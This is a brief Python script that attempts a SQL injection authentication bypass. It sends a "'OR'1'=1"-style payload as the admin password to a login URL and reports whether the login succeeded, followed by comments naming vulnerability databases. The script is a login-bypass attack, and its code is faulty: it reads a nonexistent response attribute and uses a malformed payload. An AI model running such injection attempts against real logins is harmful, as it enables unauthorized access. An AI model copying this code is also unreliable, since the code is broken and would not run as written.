import requests 

def test_sql_injection(url):
    payload = "'OR'1'=1"
    full_url = f"{url}?username=admin&password={payload}"
    response = requests.get(full_url)

    if"logged in as admin" in response.txt:
        print(f"SQL injection successful on {url}")
    else:
        print(f"SQL injection Unsuccessful on {url}")

test_sql_injection("http://example.com/login")

#attempts by attempting to log in using a payload that manipuates the underlying SQL query.
#National Database Vulnerbilities(NVD),exploit database, and MITRE's CVE - serves as a central hubs for data collection and dissemination on known vulnerabilities
